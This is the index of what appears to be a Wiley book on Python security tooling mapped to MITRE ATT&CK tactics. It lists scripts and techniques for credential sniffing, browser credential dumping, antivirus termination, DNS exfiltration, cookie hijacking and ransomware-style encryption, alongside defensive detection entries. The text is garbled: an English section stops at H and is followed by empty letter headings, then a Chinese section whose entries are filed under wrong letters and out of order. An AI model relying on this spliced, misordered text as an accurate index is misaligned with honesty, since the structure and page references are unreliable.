DetectLogonScript.py file, 80–81
DetectNonApplicationProtocol.py file, 195–196
DetectPasswordChange.py file, 208–209
detectPathModification function, 75
DetectPathModificationEvent.py file, 74–75
DetectPathModificationRegistry.py file, 69–70
DetectRegistryAutorun.py file, 62–63
DetectSMB.py file, 145–146
directories, walking with Python, 99–100
dirnames, 99
dirpath, 99
disabling antivirus, 90–93
Discovery tactic
- about, 125–126, 138–139
- Account Discovery technique, 126–133
- File and Directory Discovery technique, 133–138
- suggested exercises, 139
DNS lookup, 12–13
DNS requests, 15
DNS response, 15–16
DNS scan, 3, 5
DNSExfiltrationClient.py file, 185
DNSExfiltrationServer.py file, 186–187
DNSExploration.py file, 10–11
DNSRequest function, 12
DNSScan function, 5–6
do_GET function, 178
Domain Name System (DNS), 10–17
Download Code tab, 2
duplicates, detecting, 85

**E**

editPathValue function, 67
Email Collection technique, 162–166
embedded data, detecting, 190–191
EmptyClipboard function, 159
enabling
- audit events, 71–73
- file auditing, 110–111
- full access to admin shares, 143–144
encoded data, identifying, 181
encoding algorithms, 190
encrypt function, 172
encrypted channel client, 171–172
encrypted channel server, 172–173
Encrypted Channel technique, 170–176
EncryptedChannelClient.py file, 171
EncryptedChannelServer.py file, 172–173
encryption
- data for impact, 200–202
- detecting encrypted traffic, 175–176
- files, 202
entropy, 175, 190, 204–205
event codes, 26
event monitoring, for defenders with WMI, 42–47
EvtNext function, 45
EvtQuery function, 45
EvtRender function, 45
executeRemoteScript function, 144

**F**

field data, extracting, 181
File and Directory Discovery technique, 133–138
File Transfer Protocol (FTP), sniffing passwords, 116–117
FileDiscovery.py file, 133–134
filenames, 99
files
- archive, searching, 165
- calculating entropies, 204–205
- decrypting, 202
- detecting encryption, 203–205
- enabling auditing, 110–111
- encrypting, 202
- finding, 204
- hiding in alternate data streams, 96–98
- honeypot, 136–138
- identifying to encrypt, 201–202
- identifying valuable, 133–134
- monitoring operations, 146–147
- parsing different formats, 135–136
- transferring via admin shares, 144
FindEmailArchives.py file, 164–165
findFiles function, 204
findModules function, 85
findPII function, 135
flags, 28
Flags, 45
folders, 133–134, 136–138. *See also* files
ftplib library, 121

**G**

GetClipboardData function, 159
GetClipboardOwner function, 161–162
GetDriveType function, 36
gethostbyaddr function, 12–13
Get-Item utility, 100–101
GetLogicalDriveStrings function, 35–36
getpwall function, 207
getTimestamps function, 138
GetWindowThreadProcessID function, 162
glob library, 165
Google Chrome. *See* Chrome (Google)

**H**

Hide Artifacts technique, 95–102
hiding files in alternate data streams, 96–98
Hierarchical File System (HFS), 96
Hijack Execution Flow technique
- about, 65, 81
- detecting suspicious Python libraries, 83–86
- injecting malicious Python libraries, 82–83
- modifying Windows Path, 65–69
- path management for defenders, 69–76
HKU hive, searching, 64
honeypot files and folders, creating, 136–138
HoneyResolver.py file, 14–15
HoneyScan.py file, 6–7
host, 150
HostSearch function, 12
HTTP(S) protocol, 177
hwnd, 161

**I**

--icon=icon, 33
Impact tactic
- about, 199–200, 211

**J**

**K**

**L**

**M**

**N**

**O**

**P**

**Q**

**R**

**S**

**T**

**U**

**V**

**W**

**X**

**Y**

**Z**

## 账户访问移除技术，205–211

## 为影响而加密数据技术，200–205

建议练习，212

## 防御规避技术，90–95

在scapy中实现SYN扫描，4–5

识别导入，85

## 初始访问战术

概述，19–20，37

通过可移动介质复制技术，31–36

建议练习，37

有效账户技术，20–31

初始化向量（IV），109

注入恶意Python库，82–83

invoke-wmimethod win32_process，41

IP地址，8

## K

密钥，60，61，68

## L

LastLogin.py文件，130

## 横向移动战术

概述，141–142，154

远程服务技术，142–148

建议练习，155

使用替代认证材料技术，148–154

库。参见特定库

Linux密码，207，210–211

LocalEmailFiles.py文件，163

--log-level=ERROR，33

登录脚本，79–81

LogonScript.py文件，78–79

logtype，28

lparam，161

## M

MAC地址，8

main函数，12

创建恶意登录脚本，78–80

注入恶意Python库，82–83

调度恶意任务，47–50

恶意.py文件，33

Microsoft Office文件，135

## MITRE ATT&CK框架

概述，1–2

收集战术，157–167

命令与控制战术，169–182

凭证访问战术，105–123

防御规避战术，89–102

发现战术，125–139

执行战术，39–53

数据渗出战术，183–197

影响战术，199–212

初始访问战术，19–37

横向移动战术，141–155

持久化战术，55–76

权限提升战术，77–87

## MITRE Pre-ATT&CK框架

概述，1，17

建议练习，17–18

侦察技术，2

操作模式，109

ModifyClipboard.py文件，158–159

MonitorClipboard.py文件，160

MonitorDecoyContent.py文件，136–137

msg，161

## N

name，150

-name create，41

--name=exename，33

namelist函数，165

net use命令，144

创建欺骗性网络连接，120–123

网络嗅探技术，114–123

NetworkCredentialSniffing.py文件，114–115

网络扫描，2–9

新技术文件系统（NTFS），96

非应用层协议技术，191–197

NonApplicationClient.py文件，193

NonApplicationServer.py文件，193

NTLM安全服务提供程序（NTLMSSP）结构，148

端口，8

PortScan.py文件，3

powershell，41

## PowerShell

使用PowerShell检测ADS，100–101

使用PowerShell启动进程，41–42

解析输出，101–102

print命令，194

## O

攻击性DNS探索，10–13

离线Outlook数据文件（OST），162

--onefile，33

open()函数，22

OpenClipboard函数，159

OpenEventLog()函数，28

OpenKey函数，60–61，67，79

os.path.isfile函数，36

os.system()函数，34，98

os.walk函数，99–100

Outlook数据文件（PST），162

解析输出，109

## 权限提升战术

概述，77–78，86

启动或登录初始化脚本技术，78–81

劫持执行流技术，81–86

建议练习，87

## 进程

使用WMI创建进程，41

使用PowerShell启动进程，41–42

终止进程，93

process_iter()函数，36

processPayLoads函数，175–176

属性对话框，111

协议隧道客户端，177

协议隧道服务器，177–179

协议隧道技术，176–181

ProtocolDecoder.py文件，179–180

ProtocolTunnelingClient.py文件，177

ProtocolTunnelingServer.py文件，178

psutil包，36

pwd命令，144–145

pyinstaller包，32–33

## P

pandas库，175

## 解析

不同文件格式，135–136

输出，109

PowerShell输出，101–102

## 密码

访问Windows策略以获取密码，128–129

解密密码，109

FTP密码，116–117

Linux密码，207，210–211

监控Chrome密码，110–114

SMTP密码，117–119

使用scapy嗅探密码，114–121

Windows密码，207，209–210

-path，100

Path，45

## 持久化战术

概述，55–56，76

启动或登录自动执行技术，56–62

劫持执行流技术，65–69

建议练习，76

个人身份信息（PII），135

基于端口的协议识别，116

## Python

在Python中访问Windows事件日志，28

在Python中访问WMI事件日志，45

在Python中使用ADS，97–98

将脚本转换为Windows可执行文件，32–33

创建库，83

检测可疑库，83–86

Python如何查找库，82–83

使用Python修改Autorun键，60–61

在Python中执行Telnet查询，23

在Python中启动SSH连接，22

使用Python遍历目录，99–100

PythonLibraryMismatch.py文件，84

## Q

Query，45

QueryEventLog函数，28，75，209

QueryInfoKey函数，63，64，70，81，92

查询，5，51，63，108–109

计划任务/作业技术，47–53

ScheduleTracker.py文件，50–51

调度任务，47–53

scipy库，175

搜索开放技术数据库技术，9–17

searchArchiveFile函数，165

密钥，109

安全外壳（SSH），22

select_ProcessId，41

服务器消息块（SMB），40，145

## 服务器

概述，28

替代协议服务器，186–188

加密通道服务器，172–173

非应用层服务器，193–194

协议隧道服务器，177–179

Session，45

SetClipboardText函数，159

SetValueEx函数，61，68，79

signal库，93，95

捕获信号，95

SMTP，提取密码，117–119

sniff函数，7–8

## 嗅探

嗅探FTP密码，116–117

使用scapy嗅探密码，114–121

源端口，4

split()函数，22，51

sqlite3库，109

SSHLogin函数，22

-stream，100

StringInserts值，30

strip()函数，22

stripSuffix函数，15

sub_key，60

SYN扫描，3–5

SYNScan函数，4，5–6，7

sys.modules.keys()函数，85

## R

勒索软件，200

rclass，16

rdata，16

ReadEventLog()函数，28

read_unit()函数，23

read_until函数，121

## 侦察与资源开发战术

概述，1–2

主动扫描技术，2–9

搜索开放技术数据库技术，9–17

侦察技术，2

DNS记录，11–12

递归，5

RegAutorun.py文件，57

用于数据发现的正则表达式，135

远程过程调用（RPC），40

远程服务技术，142–148

RemoteServices.py文件，142–143

识别可移动驱动器，35–36

移除对用户账户的访问，205–208

替换剪贴板数据，159

通过可移动介质复制技术，31–36

reply函数，16

requests库，177

reserved，61，68

resolve函数，12，15

反向DNS查找，12–13

ReverseDNS函数，12–13

rname，16

root.findall()方法，46

rtype，16

## S

扫描网络，2–9

scapy，2–6，114–121

## T

TaskScheduler.py文件，47–48

TCP标志，4，8–9

Telnet，23，119–120

TelnetLogin函数，23

TerminateAntivirus.py文件，93

终止进程，93

TestDefaultCredentials.py文件，20–21

文本文件，135

timedelta函数，49

通过时间戳检测Path修改，69–71

使用scapy监控流量，7–8

通过管理共享传输文件，144

ttl，16

type，61，68

win32api包，35–36

win32evtlog库，28，45，85，132

win32evtlog.py，83

win32file包，35–36

Win32_group函数，128

## Windows

访问密码策略，128–129

更改密码，207

将可执行Python脚本转换为Windows可执行文件，32–33

检测密码更改，209–210

利用注册表Autorun，56–62

登录类型，27

为防御者监控注册表，62–65

查询注册表键，63

Windows数据保护API（DPAPI），108

Windows事件日志，25–28，43–44

## Windows管理规范（WMI）

概述，40，98，207

在Python中访问事件日志，45

为防御者监控事件，42–47

使用WMI执行代码，40–42

Windows Path，65–71

winreg库，60，67

擦除器，200

WMIDetection.py文件，42–43

WMIExecution.py文件，40–41

wparam，161

Write-Host，42

## U

UDP端口号，5

识别对默认账户的未授权访问，30

URL编码，190

使用替代认证材料技术，148–154

用户访问控制（UAC），143

## 用户账户。另请参阅管理员账户

概述，130–133

收集数据，126–130

为防御者监控，24–41

移除访问权限，205–208

UserDiscovery.py文件，126–127

## V

有效账户技术，20–31

ValidAccountDetection.py文件，24–25

value，61，68，150

value_name，61，68

## W

使用Python遍历目录，99–100

从Web浏览器转储凭证，106–110

Web会话Cookie，149–154

WebSessionCookieHijack.py文件，149

## X

在事件日志中处理XML数据，45–46

xml.etree.ElementTree .fromstring函数，45–46

## WILEY 最终用户许可协议

请访问 www.wiley.com/go/eula 以获取 Wiley 电子书最终用户许可协议。